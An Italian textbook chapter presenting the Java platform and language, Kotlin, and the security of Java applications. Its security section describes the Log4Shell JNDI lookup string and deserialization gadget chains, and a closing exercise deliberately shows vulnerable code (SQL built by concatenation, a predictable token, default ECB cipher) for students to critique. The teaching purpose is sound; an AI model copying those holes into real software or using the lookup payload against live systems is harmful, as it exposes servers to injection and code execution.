<p class="lead">Java è da trent'anni uno dei linguaggi più usati al mondo: gestisce i sistemi delle banche, delle assicurazioni e della pubblica amministrazione, i servizi web delle grandi aziende, i sistemi di elaborazione dei dati come Kafka, Hadoop e Spark, e per un decennio è stato il linguaggio di Android. Kotlin, nato nel 2011 come "Java migliore", gira sulla stessa macchina virtuale, interopera completamente con Java ed è oggi il linguaggio raccomandato per lo sviluppo Android. Questo capitolo li presenta insieme: prima la piattaforma Java e il linguaggio nelle sue forme moderne, poi Kotlin con le sue differenze, infine i problemi di sicurezza che hanno segnato l'ecosistema, da Log4Shell alla deserializzazione.</p>

!!! obiettivi "Obiettivi del capitolo"
    Al termine del capitolo saprai:

    - descrivere la piattaforma Java: JVM, bytecode, compilatore JIT, garbage collector e versioni LTS;
    - distinguere tipi primitivi e riferimenti, e usare correttamente stringhe, uguaglianza e `hashCode`;
    - progettare con classi, interfacce, record, classi sigillate e pattern matching;
    - usare generici, collezioni, lambda e stream;
    - gestire le eccezioni controllate e le risorse con `try-with-resources`;
    - scrivere codice concorrente con executor, `CompletableFuture` e thread virtuali;
    - usare Kotlin con la sua sicurezza rispetto ai nulli, le data class, le funzioni di estensione e le coroutine;
    - riconoscere le vulnerabilità tipiche delle applicazioni Java: deserializzazione, iniezione, dipendenze vulnerabili.

## La piattaforma Java

### Storia e versioni

Java nacque nel 1991 in un piccolo gruppo di Sun Microsystems guidato da **James Gosling**, con il nome Oak, per programmare elettrodomestici e decoder televisivi. Il progetto fu riorientato verso il web nascente e il linguaggio fu presentato nel maggio 1995, con lo slogan "*write once, run anywhere*": un programma compilato una volta gira su qualsiasi sistema dotato di una macchina virtuale Java. Le *applet* nelle pagine web ebbero vita breve, ma Java conquistò i server aziendali e, dal 2008, i telefoni Android. Nel 2010 Oracle acquistò Sun e con essa Java; dal 2006 il codice è open source nel progetto **OpenJDK**, da cui derivano le distribuzioni gratuite di Eclipse Adoptium (Temurin), Amazon, Microsoft, Red Hat e Azul.

Dal 2018 esce una nuova versione ogni sei mesi, a marzo e a settembre; ogni due anni una versione è a **supporto di lungo termine** (LTS) e riceve aggiornamenti per molti anni. Le versioni LTS sono la 8 (2014, con lambda e stream), la 11 (2018), la 17 (2021, con record e classi sigillate), la 21 (2023, con thread virtuali e pattern matching completo) e la 25 (2025). Le aziende migrano da una LTS all'altra, e in produzione convivono spesso versioni molto diverse. Gli esempi di questo capitolo usano Java 21.

### JVM, bytecode e JIT

Il compilatore `javac` traduce i file sorgente `.java` in file `.class` contenenti **bytecode**, istruzioni per una macchina virtuale a pila indipendente dal processore, come quella di Python (capitolo 12). La **JVM** (*Java Virtual Machine*) carica le classi, ne verifica il bytecode per garantire che non violi le regole di sicurezza dei tipi, e lo esegue. Il cuore delle prestazioni di Java è il compilatore **JIT** (*just-in-time*) di HotSpot: la JVM inizia interpretando il bytecode, misura quali metodi vengono eseguiti più spesso e li compila in codice macchina ottimizzato, usando informazioni raccolte durante l'esecuzione che un compilatore tradizionale non avrebbe, come i tipi effettivamente usati in una chiamata virtuale. Dopo il periodo di "riscaldamento", un programma Java raggiunge prestazioni vicine a quelle del C++.

<figure>
<img src="fig/c15_jvm.svg" alt="">
<figcaption>Figura – La piattaforma Java: javac e kotlinc producono lo stesso bytecode, che la JVM verifica, interpreta e, per i metodi più usati, compila in codice macchina con il JIT; il garbage collector gestisce l'heap. In alternativa, GraalVM Native Image compila tutto in anticipo in un eseguibile nativo.</figcaption>
</figure>

La memoria è gestita da un **garbage collector** a tracciamento (capitolo 11). La JVM ne offre diversi, con compromessi diversi tra velocità complessiva e durata delle pause: **G1**, quello predefinito, divide l'heap in regioni e punta a pause brevi e prevedibili; **ZGC** e **Shenandoah** mantengono le pause sotto il millisecondo anche con heap di terabyte, a costo di un po' di capacità di calcolo; **Parallel** massimizza la quantità di lavoro svolto, adatto ai calcoli in lotti.

Sulla JVM girano molti linguaggi oltre a Java: **Kotlin**, **Scala**, **Groovy** e **Clojure** producono bytecode e possono usare tutte le librerie Java. Il progetto **GraalVM** permette anche la compilazione anticipata (*ahead-of-time*) in un eseguibile nativo, con avvio in pochi millisecondi e meno memoria, utile per i microservizi e le funzioni serverless (capitolo 10).

### Strumenti e progetti

Un programma Java minimale si compila ed esegue con `javac` e `java`; dalla versione 11 un singolo file si esegue direttamente con `java Programma.java`. I progetti reali si costruiscono con **Maven**, che descrive progetto e dipendenze in un file XML (`pom.xml`) e scarica le librerie dal repository Maven Central, oppure con **Gradle**, che usa un linguaggio di configurazione in Kotlin o Groovy ed è lo strumento standard di Android. I test si scrivono con **JUnit 5**, spesso insieme a **Mockito** per simulare le dipendenze e **AssertJ** per asserzioni leggibili. Gli ambienti di sviluppo più usati sono IntelliJ IDEA di JetBrains, Eclipse e Visual Studio Code.

## Il linguaggio Java

### Tipi primitivi e riferimenti

Java ha otto **tipi primitivi**, con dimensioni fissate dalla specifica su ogni piattaforma, a differenza del C: `byte` (8 bit), `short` (16), `int` (32), `long` (64), `float` e `double` (IEEE 754), `char` (16 bit, un'unità di codice UTF-16) e `boolean`. Tutti gli interi hanno segno, e l'overflow è definito: il valore riparte dal minimo, senza errori, per cui `Integer.MAX_VALUE + 1` vale `Integer.MIN_VALUE`. Per i calcoli che devono segnalare l'overflow si usano `Math.addExact` e simili; per i numeri arbitrariamente grandi e per il denaro, `BigInteger` e `BigDecimal`.

Tutti gli altri valori sono **oggetti**, a cui si accede tramite **riferimenti**. Un riferimento può valere `null`, e usarlo solleva `NullPointerException`, l'eccezione più comune di Java, che Tony Hoare ha chiamato il suo "errore da un miliardo di dollari" (capitolo 11). Gli array sono oggetti che conoscono la propria lunghezza e controllano gli indici, sollevando `ArrayIndexOutOfBoundsException`: in Java un buffer overflow è impossibile.

Ogni tipo primitivo ha una classe "involucro" (`Integer`, `Long`, `Double`…) usata nelle collezioni, che contengono solo oggetti; la conversione automatica tra le due forme (*autoboxing*) è comoda ma nasconde alcuni tranelli, come il confronto con `==` di due `Integer`.

### Uguaglianza e stringhe

L'operatore `==` confronta i valori per i primitivi, ma le **identità** per gli oggetti: due stringhe con lo stesso contenuto possono essere oggetti diversi. Il confronto dei contenuti si fa con il metodo **`equals`**. Le classi che ridefiniscono `equals` devono ridefinire coerentemente anche **`hashCode`**: due oggetti uguali devono avere lo stesso hash, altrimenti le tabelle hash (`HashMap`, `HashSet`) non li ritrovano.

```java
String a = "rete";
String b = new String("rete");
System.out.println(a == b);           // false: oggetti diversi
System.out.println(a.equals(b));      // true: stesso contenuto

Integer x = 127, y = 127, z = 1000, w = 1000;
System.out.println(x == y);           // true: valori da -128 a 127 in cache
System.out.println(z == w);           // false: oggetti diversi
System.out.println(z.equals(w));      // true
```

Le stringhe (`String`) sono **immutabili**: ogni operazione ne crea una nuova. Concatenare stringhe in un ciclo crea quindi molti oggetti temporanei, e per costruire una stringa a pezzi si usa `StringBuilder`. I **blocchi di testo** (Java 15) permettono di scrivere stringhe su più righe tra triple virgolette, utili per JSON, SQL e HTML nei test.

### Classi, interfacce ed ereditarietà

Java è un linguaggio a oggetti in senso stretto: tutto il codice sta dentro le classi. Una classe può estendere una sola classe (ereditarietà singola) ma implementare più **interfacce**, che dalla versione 8 possono avere metodi con un'implementazione predefinita (`default`). I modificatori di accesso `private`, `protected`, `public` e quello predefinito (visibile nel pacchetto) controllano la visibilità; `final` impedisce di ridefinire un metodo, di estendere una classe o di riassegnare una variabile; `static` indica membri della classe anziché delle istanze. Tutti i metodi non `final` e non `static` sono virtuali.

Il Java moderno ha aggiunto costrutti che riducono drasticamente il codice ripetitivo. I **record** (Java 16) sono classi immutabili per i dati: costruttore, metodi di accesso, `equals`, `hashCode` e `toString` sono generati dal compilatore. Le **classi e interfacce sigillate** (Java 17) elencano le sole sottoclassi ammesse, e permettono al compilatore di verificare che uno `switch` le consideri tutte. Il **pattern matching** per `instanceof` e per `switch` (Java 21) estrae i componenti degli oggetti. Insieme realizzano in Java i tipi algebrici visti nel capitolo 11.

```java
sealed interface Evento permits Accesso, Errore, Disconnessione {}
record Accesso(String utente, String ip) implements Evento {}
record Errore(int codice, String messaggio) implements Evento {}
record Disconnessione(String utente) implements Evento {}

static String descrivi(Evento e) {
    return switch (e) {                       // esaustivo: niente default
        case Accesso(var u, var ip) -> u + " entra da " + ip;
        case Errore(var c, var m) when c >= 500 -> "errore grave " + c + ": " + m;
        case Errore(var c, var m) -> "errore " + c;
        case Disconnessione(var u) -> u + " esce";
    };
}
```

### Generici e collezioni

I **generici** (Java 5) permettono di scrivere classi e metodi parametrizzati sui tipi: `List<String>`, `Map<String, List<Integer>>`. A differenza dei template del C++, sono implementati con la **cancellazione dei tipi** (*type erasure*): il compilatore verifica i tipi e poi li cancella, e durante l'esecuzione una `List<String>` e una `List<Integer>` sono la stessa classe. La scelta garantì la compatibilità con il codice precedente, ma ha dei limiti: non si può scrivere `new T()`, né sapere a runtime il parametro di una lista. I **caratteri jolly** (`List<? extends Number>`, `List<? super Integer>`) esprimono la varianza.

Il **Java Collections Framework** offre interfacce e implementazioni: `List` (`ArrayList`, `LinkedList`), `Set` (`HashSet`, `LinkedHashSet` che conserva l'ordine di inserimento, `TreeSet` ordinato), `Map` (`HashMap`, `LinkedHashMap`, `TreeMap`), `Deque` (`ArrayDeque`), `PriorityQueue`. Le costanti di complessità sono quelle già viste per Python e C++. I metodi di fabbrica `List.of`, `Set.of` e `Map.of` creano collezioni **immutabili**, e le *sequenced collections* di Java 21 offrono metodi uniformi come `getFirst`, `getLast` e `reversed`.

### Lambda e stream

Dalla versione 8 Java ha le **lambda** (`x -> x * 2`) e i riferimenti a metodi (`String::length`), che implementano le **interfacce funzionali**, interfacce con un solo metodo astratto come `Function<T, R>`, `Predicate<T>`, `Supplier<T>` e `Comparator<T>`. Gli **stream** permettono di elaborare le collezioni in stile funzionale, con operazioni intermedie pigre (`filter`, `map`, `sorted`, `distinct`) e un'operazione terminale (`collect`, `count`, `reduce`, `forEach`). I **collettori** della classe `Collectors` raggruppano, partizionano, contano e calcolano statistiche.

```java
record Voto(String studente, String materia, int valore) {}

List<Voto> voti = List.of(
    new Voto("Anna", "Reti", 28), new Voto("Luca", "Reti", 24),
    new Voto("Anna", "Basi di dati", 30), new Voto("Luca", "Sistemi", 27));

Map<String, Double> medie = voti.stream()
    .collect(Collectors.groupingBy(Voto::studente, TreeMap::new,
             Collectors.averagingInt(Voto::valore)));
// {Anna=29.0, Luca=25.5}

List<String> eccellenze = voti.stream()
    .filter(v -> v.valore() >= 28)
    .map(v -> v.studente() + " in " + v.materia())
    .toList();
// [Anna in Reti, Anna in Basi di dati]
```

La classe **`Optional<T>`** rappresenta un risultato che può mancare, ed è il tipo restituito da operazioni come `findFirst` e `max`; si usa come valore di ritorno, non per i campi o i parametri. Con `parallelStream()` lo stesso calcolo viene suddiviso su più core, ma conviene solo per grandi quantità di dati e operazioni senza effetti collaterali.

### Eccezioni e risorse

Java distingue le **eccezioni controllate** (*checked*), sottoclassi di `Exception` come `IOException` e `SQLException`, che un metodo deve dichiarare con `throws` e il chiamante deve gestire o rilanciare, dalle **eccezioni non controllate**, sottoclassi di `RuntimeException` come `NullPointerException` e `IllegalArgumentException`, che indicano di solito errori di programmazione. Le eccezioni controllate sono un esperimento unico tra i linguaggi più diffusi: rendono esplicito nel tipo che cosa può andare storto, ma nella pratica portano spesso a blocchi `catch` vuoti o a rilanci generici; per questo Kotlin, C# e i framework moderni non le usano.

Le risorse si gestiscono con **`try-with-resources`**: ogni oggetto che implementa `AutoCloseable` dichiarato tra parentesi viene chiuso automaticamente alla fine del blocco, anche in caso di eccezione, in ordine inverso a quello di apertura. È l'equivalente del `with` di Python e una forma limitata del RAII del C++.

```java
static long contaErrori(Path log) throws IOException {
    try (Stream<String> righe = Files.lines(log)) {     // chiuso in ogni caso
        return righe.filter(r -> r.contains(" ERROR ")).count();
    }
}
```

### Concorrenza e thread virtuali

Java ha avuto i thread fin dalla prima versione, e il pacchetto `java.util.concurrent` offre strumenti di alto livello: gli **executor** gestiscono un insieme di thread a cui si sottopongono compiti, le **collezioni concorrenti** (`ConcurrentHashMap`, code bloccanti) sono sicure senza lock esterni, le classi **atomiche** e i **lock** espliciti completano il quadro, e **`CompletableFuture`** compone operazioni asincrone. La parola chiave `synchronized` protegge un metodo o un blocco con il lock implicito dell'oggetto, e `volatile` garantisce la visibilità tra thread delle scritture su una variabile.

La novità più importante degli ultimi anni sono i **thread virtuali** (Java 21, progetto Loom). Un thread tradizionale corrisponde a un thread del sistema operativo, con uno stack di circa un megabyte, e un server ne può gestire qualche migliaio. Un thread virtuale è gestito dalla JVM, che lo esegue su un piccolo insieme di thread di sistema e lo "parcheggia" quando si blocca su un'operazione di input/output, liberando il thread di sistema per un altro. Se ne possono creare milioni, e si scrive codice sequenziale e bloccante, semplice da leggere e da depurare, con l'efficienza della programmazione asincrona: è la stessa idea di `asyncio` e delle coroutine, senza dover cambiare il modo di scrivere le funzioni.

<figure>
<img src="fig/c15_virtuali.svg" alt="">
<figcaption>Figura – I thread virtuali: molti thread virtuali vengono eseguiti a turno su pochi thread di sistema (i <em>carrier</em>); quando uno si blocca su un'operazione di input/output viene parcheggiato nell'heap e il suo carrier passa subito a un altro.</figcaption>
</figure>

```java
try (var executor = Executors.newVirtualThreadPerTaskExecutor()) {
    for (int i = 0; i < 100_000; i++) {
        int n = i;
        executor.submit(() -> {
            Thread.sleep(Duration.ofSeconds(1));   // blocca solo il thread virtuale
            return n;
        });
    }
}   // la chiusura attende tutti i compiti: poco più di un secondo in tutto
```

## Kotlin

### Storia e obiettivi

Kotlin fu presentato nel 2011 da **JetBrains**, l'azienda di IntelliJ IDEA, che voleva un linguaggio più conciso e sicuro di Java per i propri prodotti, ma pienamente compatibile con il codice Java esistente; il nome viene da un'isola vicina a San Pietroburgo, dove lavorava il gruppo di sviluppo. La versione 1.0 uscì nel 2016. Nel 2017 Google annunciò il supporto ufficiale a Kotlin per Android, e nel 2019 lo dichiarò il linguaggio preferito per le nuove applicazioni (*Kotlin-first*): oggi la grande maggioranza delle app Android professionali è scritta in Kotlin, insieme alla libreria per le interfacce Jetpack Compose (capitolo 22). Kotlin 2.0 (2024) ha introdotto un nuovo compilatore, K2, molto più veloce.

Kotlin compila in bytecode JVM, ma anche in JavaScript, in WebAssembly e in codice nativo: **Kotlin Multiplatform** permette di condividere la logica di un'applicazione tra Android, iOS, web e desktop, mantenendo le interfacce native di ciascuna piattaforma. Sul lato server è usato con framework come Spring Boot e Ktor.

### Le differenze principali da Java

Kotlin mantiene il modello a oggetti e i tipi di Java, ma ne rimuove gran parte del codice ripetitivo e ne corregge diversi difetti di progetto.

- **Variabili**: `val` dichiara un riferimento non riassegnabile, `var` uno modificabile; il tipo viene dedotto. La regola è usare `val` ovunque sia possibile.
- **Sicurezza rispetto ai nulli**: i tipi normali non ammettono `null`; un tipo che lo ammette si scrive con il punto interrogativo, `String?`, e il compilatore impedisce di usarlo senza averlo prima verificato.
- **Data class**: l'equivalente dei record di Java, con in più il metodo `copy` per creare una copia modificata e la scomposizione in variabili.
- **Funzioni di primo livello**, fuori dalle classi, e **funzioni di estensione**, che aggiungono metodi a classi esistenti senza modificarle.
- **Espressioni ovunque**: `if`, `when` e `try` restituiscono un valore; `when` sostituisce lo `switch` ed è esaustivo con le classi sigillate.
- **Parametri con nome e valori predefiniti**, che eliminano la necessità di molti costruttori sovraccaricati e del pattern *builder*.
- **Collezioni** distinte in sola lettura (`List`, `Map`) e modificabili (`MutableList`, `MutableMap`), con una ricca libreria di funzioni di ordine superiore.
- **Niente eccezioni controllate**: tutte le eccezioni sono non controllate, come in C# e Python.
- **Classi `final` per impostazione predefinita**: una classe va dichiarata `open` per poter essere estesa, secondo il principio di preferire la composizione all'ereditarietà (capitolo 11).

```kotlin
data class Studente(
    val nome: String,
    val email: String? = null,
    val voti: List<Int> = emptyList(),
)

fun List<Int>.mediaOppureNull(): Double? = if (isEmpty()) null else average()

fun main() {
    val classe = listOf(
        Studente("Anna", "anna@example.org", listOf(28, 30)),
        Studente("Luca", voti = listOf(24, 27)),
        Studente("Bea"),
    )
    for ((nome, email, voti) in classe) {                  // scomposizione
        val media = voti.mediaOppureNull()?.let { "%.1f".format(it) } ?: "nessun voto"
        val contatto = email?.substringAfter('@') ?: "senza email"
        println("$nome: $media ($contatto)")
    }
    val promosso = classe[1].copy(voti = classe[1].voti + 30)
    println(promosso)
}
```

### La sicurezza rispetto ai nulli

Il sistema dei tipi di Kotlin distingue `String`, che non può mai essere nullo, da `String?`, che può esserlo. Per usare un valore di tipo `String?` bisogna dimostrare al compilatore di averlo controllato, in uno di questi modi:

- con un controllo esplicito, `if (s != null) s.length`, dopo il quale il compilatore tratta `s` come `String` (*smart cast*);
- con l'**operatore di chiamata sicura** `s?.length`, che restituisce `null` se `s` è nullo invece di sollevare un'eccezione;
- con l'**operatore Elvis** `s?.length ?: 0`, che fornisce un valore alternativo;
- con l'operatore `s!!.length`, che afferma "so che non è nullo" e solleva `NullPointerException` se l'affermazione è falsa: va usato raramente, e la sua presenza frequente in un codice Kotlin è un campanello d'allarme.

Il confine con Java è il punto delicato: un valore restituito da un metodo Java non ha informazioni sulla nullabilità, e Kotlin lo tratta come un *tipo di piattaforma* (`String!`), lasciando la responsabilità al programmatore. Le annotazioni `@Nullable` e `@NonNull` nel codice Java, riconosciute dal compilatore Kotlin, chiudono il varco.

### Classi sigillate ed espressioni `when`

Le **classi sigillate** di Kotlin, come quelle di Java 17, elencano tutte le sottoclassi ammesse, e `when` le verifica in modo esaustivo. Sono lo strumento standard per rappresentare gli stati di un'interfaccia utente o i risultati di un'operazione:

```kotlin
sealed interface Risultato<out T> {
    data class Successo<T>(val valore: T) : Risultato<T>
    data class Fallimento(val errore: String, val ritentabile: Boolean) :
        Risultato<Nothing>
    data object InCorso : Risultato<Nothing>
}

fun messaggio(r: Risultato<Int>): String = when (r) {
    is Risultato.Successo -> "ricevuti ${r.valore} record"      // smart cast
    is Risultato.Fallimento -> if (r.ritentabile) "riprovo: ${r.errore}" else r.errore
    Risultato.InCorso -> "caricamento…"
}
```

### Coroutine

Kotlin gestisce la concorrenza con le **coroutine**, funzioni sospendibili dichiarate con la parola chiave `suspend`. Una funzione `suspend` può fermarsi durante un'attesa (una richiesta di rete, un timer, la lettura di un database) senza bloccare il thread, che nel frattempo esegue altre coroutine; il compilatore la trasforma in una macchina a stati, come fanno `async` e `await` in Python e JavaScript (capitoli 11 e 12), ma senza dover segnare ogni chiamata con `await`. La libreria **kotlinx.coroutines** fornisce i costruttori di coroutine (`launch`, `async`), i *dispatcher* che decidono su quali thread eseguirle e i **flussi** (`Flow`) per sequenze asincrone di valori.

Un principio centrale è la **concorrenza strutturata**: ogni coroutine appartiene a un ambito (`coroutineScope`), che non termina finché non sono terminate tutte le coroutine figlie e che, se una di esse fallisce, annulla automaticamente le altre. Si evita così di perdere coroutine in esecuzione o errori non gestiti, problema tipico dei thread "lanciati e dimenticati".

```kotlin
import kotlinx.coroutines.*

suspend fun scarica(url: String): Int {
    delay(300)                       // sospende senza bloccare il thread
    return url.length
}

fun main() = runBlocking {
    val totale = coroutineScope {
        val a = async { scarica("https://example.org/a") }
        val b = async { scarica("https://example.org/bb") }
        a.await() + b.await()        // le due attese si sovrappongono
    }
    println("byte totali: $totale")  // dopo circa 300 ms, non 600
}
```

### Java e Kotlin a confronto

| Aspetto | Java 21 | Kotlin |
|---|---|---|
| Nulli | ammessi ovunque; `Optional` per i valori di ritorno | esclusi dai tipi normali, `T?` esplicito |
| Classi di dati | `record` (immutabili) | `data class` con `copy` |
| Tipi algebrici | interfacce sigillate e `switch` con pattern | classi sigillate e `when` |
| Ereditarietà | classi aperte per impostazione predefinita | classi `final` per impostazione predefinita |
| Eccezioni | controllate e non controllate | solo non controllate |
| Concorrenza leggera | thread virtuali | coroutine |
| Funzioni | solo metodi, dentro le classi | di primo livello, di estensione, `inline` |
| Piattaforme | JVM (e nativo con GraalVM) | JVM, Android, JavaScript, Wasm, nativo |

Le due lingue convivono senza problemi nello stesso progetto: una classe Kotlin può estendere una classe Java e viceversa, e le librerie si usano dall'uno e dall'altro linguaggio. Molte aziende migrano gradualmente, scrivendo in Kotlin solo il codice nuovo.

## La sicurezza delle applicazioni Java

La JVM elimina gli errori di memoria: niente buffer overflow, niente uso dopo la liberazione, niente puntatori non validi. Le vulnerabilità delle applicazioni Java sono quindi soprattutto **logiche** e di **iniezione**, e alcune delle più gravi della storia recente sono nate proprio nell'ecosistema Java, per la sua diffusione nei sistemi aziendali e per la sua enorme catena di dipendenze.

### La deserializzazione

Java permette di trasformare un grafo di oggetti in una sequenza di byte e di ricostruirlo (`ObjectOutputStream` e `ObjectInputStream`). Durante la ricostruzione, la JVM crea oggetti di qualsiasi classe presente nel *classpath* indicata nei dati, e ne chiama alcuni metodi, come `readObject`. Se i dati provengono da un attaccante, questi può scegliere quali classi istanziare e con quali campi, concatenando metodi di classi innocue già presenti nelle librerie (le *gadget chain*) fino a eseguire comandi sul server. Nel 2015 Chris Frohoff e Gabriel Lawrence mostrarono catene di questo tipo nella diffusissima libreria Apache Commons Collections, e lo strumento **ysoserial** le rese alla portata di tutti: server applicativi come WebLogic, WebSphere e JBoss risultarono vulnerabili per anni. È lo stesso problema già visto per `pickle` in Python (capitolo 12).

Le difese sono, in ordine di efficacia: non deserializzare mai dati non fidati con la serializzazione nativa, usando invece formati di soli dati come JSON con classi di destinazione esplicite; se proprio serve, applicare un **filtro di deserializzazione** (`ObjectInputFilter`, Java 9) che ammetta solo un elenco esplicito di classi; tenere aggiornate le librerie. Anche le librerie JSON e XML possono essere vulnerabili se configurate per accettare il nome della classe da creare dai dati stessi, come accadde a diverse versioni di Jackson con la tipizzazione polimorfica attiva.

### Log4Shell e le dipendenze

Il 9 dicembre 2021 fu resa pubblica **Log4Shell** (CVE-2021-44228), una vulnerabilità di Log4j 2, la libreria di logging più usata nel mondo Java. Log4j interpretava le espressioni `${...}` presenti nei messaggi registrati, compresa la forma `${jndi:ldap://server/oggetto}`, che faceva contattare un server LDAP esterno e caricare da esso una classe Java. Bastava quindi far registrare una stringa scelta dall'attaccante, per esempio nel campo *User-Agent* di una richiesta HTTP, nel nome di un utente o nel messaggio di una chat di un videogioco, per eseguire codice sul server. La vulnerabilità ebbe il punteggio massimo, 10 su 10, e colpì centinaia di migliaia di sistemi: Log4j era incluso, spesso indirettamente, in migliaia di prodotti, e molte organizzazioni non sapevano nemmeno di usarlo.

<figure>
<img src="fig/c15_log4shell.svg" alt="">
<figcaption>Figura – L'attacco Log4Shell: una stringa inviata dall'attaccante finisce nei log, Log4j la interpreta e contatta il server LDAP dell'attaccante, che indica dove scaricare una classe Java; la classe viene caricata ed eseguita nel server vittima.</figcaption>
</figure>

!!! storia "Equifax, 2017"
    Nel marzo 2017 fu pubblicata una vulnerabilità del framework web Apache Struts 2 (CVE-2017-5638), che permetteva di eseguire comandi sul server inviando un'intestazione `Content-Type` contenente un'espressione OGNL, il linguaggio di espressioni usato da Struts. La correzione era disponibile lo stesso giorno. L'agenzia di valutazione del credito statunitense Equifax non aggiornò un proprio portale, e tra maggio e luglio gli attaccanti sottrassero i dati personali di circa 147 milioni di persone. L'incidente costò all'azienda centinaia di milioni di dollari tra sanzioni e risarcimenti, e divenne il caso di studio per eccellenza sull'importanza della gestione degli aggiornamenti delle dipendenze.

Log4Shell ed Equifax hanno reso evidente il problema della **catena di fornitura del software**: un'applicazione Java media dipende da decine o centinaia di librerie, ciascuna con le proprie dipendenze. Le contromisure sono l'inventario delle dipendenze, cioè la **SBOM** (*Software Bill of Materials*) nei formati CycloneDX o SPDX, generata automaticamente da Maven e Gradle; la verifica continua delle vulnerabilità note con strumenti come OWASP Dependency-Check, Dependabot o Snyk; e processi di aggiornamento rapidi e automatizzati (capitolo 36).

### Altre vulnerabilità tipiche

- **Iniezione SQL**: si evita usando sempre `PreparedStatement` con parametri, o un ORM come Hibernate e JPA con query parametrizzate, mai concatenando stringhe (capitolo 19). Attenzione anche alle query costruite dinamicamente in JPQL e HQL.
- **XXE** (*XML External Entity*): i parser XML di Java, nella configurazione predefinita storica, risolvono le entità esterne, permettendo a un documento XML malevolo di leggere file del server o di fare richieste verso la rete interna. Si disabilitano le DTD e le entità esterne in ogni parser (capitolo 30).
- **Iniezione di espressioni**: linguaggi di espressioni come OGNL, SpEL di Spring ed EL, valutati su dati dell'utente, hanno causato molte vulnerabilità di esecuzione di codice remoto, compresa Spring4Shell (2022).
- **Numeri casuali**: `java.util.Random` è prevedibile; per token, chiavi e identificativi di sessione si usa `java.security.SecureRandom`.
- **Crittografia**: l'API `Cipher.getInstance("AES")` usa per impostazione predefinita la modalità ECB, insicura (capitolo 27); si specifica sempre la modalità, per esempio `"AES/GCM/NoPadding"`.
- **Confronto dei segreti**: `MessageDigest.isEqual` confronta in tempo costante, `Arrays.equals` e `String.equals` no.

!!! sicurezza "Kotlin e la sicurezza"
    Kotlin elimina per costruzione molte `NullPointerException`, che nei servizi possono diventare negazioni del servizio, e incoraggia l'immutabilità. Per il resto condivide con Java la piattaforma, le librerie e quindi le vulnerabilità: un'applicazione Kotlin con Spring o Ktor è esposta alla deserializzazione, all'iniezione e alle dipendenze vulnerabili esattamente come una in Java. Sulle app Android si aggiungono i problemi specifici della piattaforma mobile, come i dati salvati in chiaro e i componenti esportati per errore (capitolo 22).

## !Riepilogo

- Java compila in bytecode eseguito dalla JVM, che lo verifica, lo interpreta e compila con il JIT i metodi più usati; il garbage collector gestisce la memoria. Le versioni LTS (8, 11, 17, 21, 25) sono quelle usate in produzione.
- I tipi primitivi hanno dimensioni fisse e overflow definito; tutti gli altri valori sono oggetti raggiunti tramite riferimenti, che possono essere `null`. `==` confronta le identità, `equals` i contenuti, e `hashCode` deve essere coerente con `equals`.
- Record, interfacce sigillate e pattern matching realizzano i tipi algebrici; i generici usano la cancellazione dei tipi; le collezioni immutabili si creano con `List.of` e simili.
- Lambda, stream e collettori permettono l'elaborazione funzionale delle collezioni; `Optional` rappresenta un risultato che può mancare.
- Le eccezioni controllate vanno dichiarate; `try-with-resources` chiude le risorse in ogni caso.
- Executor, collezioni concorrenti e `CompletableFuture` gestiscono la concorrenza; i thread virtuali permettono milioni di attività bloccanti con codice sequenziale.
- Kotlin interopera con Java ed elimina gran parte del codice ripetitivo: tipi non nulli per impostazione predefinita, data class, funzioni di estensione, `when` esaustivo, classi `final`, coroutine con concorrenza strutturata.
- Le vulnerabilità tipiche dell'ecosistema sono la deserializzazione di dati non fidati, l'iniezione (SQL, espressioni, XXE, JNDI come in Log4Shell) e le dipendenze vulnerabili, da gestire con SBOM, scansione continua e aggiornamenti rapidi.

## !Esercizi di teoria

<p class="esercizio"><span class="liv">◆</span> <b>1.</b> Che cosa significa "write once, run anywhere"? Quale componente lo rende possibile?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>2.</b> Perché un programma Java è lento nei primi secondi e poi accelera? Che cosa fa il compilatore JIT che un compilatore anticipato non può fare?</p>
<p class="esercizio"><span class="liv">◆</span> <b>3.</b> Che cosa stampano <code>Integer.MAX_VALUE + 1</code>, <code>"rete" == new String("rete")</code> e, con <code>Integer a = 1000, b = 1000</code>, l'espressione <code>a == b</code>? Perché?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>4.</b> Una classe <code>Punto</code> ridefinisce <code>equals</code> ma non <code>hashCode</code>. Che cosa succede inserendo due punti uguali in un <code>HashSet</code>? Come si evita il problema in Java moderno?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>5.</b> Che cos'è la cancellazione dei tipi? Perché in Java non si può scrivere <code>new T[10]</code> dentro una classe generica?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>6.</b> Riscrivi con uno stream: dato un elenco di parole, ottieni la mappa dalla lunghezza all'elenco ordinato delle parole di quella lunghezza.</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>7.</b> Che differenza c'è tra eccezioni controllate e non controllate? Quali critiche hanno ricevuto le prime?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>8.</b> Perché un server con 200 thread di sistema impiega circa 5 secondi per servire 10 000 richieste che attendono 100 ms ciascuna, mentre con i thread virtuali ne bastano circa 0,2? Quando invece i thread virtuali non aiutano?</p>
<p class="esercizio"><span class="liv">◆</span> <b>9.</b> In Kotlin, che differenza c'è tra <code>String</code> e <code>String?</code>? Che cosa fanno gli operatori <code>?.</code>, <code>?:</code> e <code>!!</code>?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>10.</b> Riscrivi in Kotlin la classe Java seguente nel modo più idiomatico.</p>

```java
public final class Prodotto {
    private final String nome;
    private final double prezzo;
    public Prodotto(String nome, double prezzo) {
        this.nome = nome;
        this.prezzo = prezzo;
    }
    public String getNome() { return nome; }
    public double getPrezzo() { return prezzo; }
    // più equals, hashCode e toString
}
```

<p class="esercizio"><span class="liv">◆◆</span> <b>11.</b> Che cos'è la concorrenza strutturata delle coroutine Kotlin? Quale problema dei thread tradizionali risolve?</p>
<p class="esercizio"><span class="liv">◆◆◆</span> <b>12.</b> Spiega come funzionava Log4Shell. Perché bastava che un'applicazione registrasse nei log un campo inviato dall'utente?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>13.</b> Perché deserializzare con <code>ObjectInputStream</code> dati ricevuti dalla rete è pericoloso anche se il programma controlla subito dopo il tipo dell'oggetto ottenuto?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>14.</b> Trova i problemi di sicurezza in questo codice.</p>

```java
String query = "SELECT * FROM utenti WHERE nome = '" + nome + "'";
ResultSet rs = connessione.createStatement().executeQuery(query);
String token = Long.toHexString(new Random().nextLong());
Cipher c = Cipher.getInstance("AES");
```

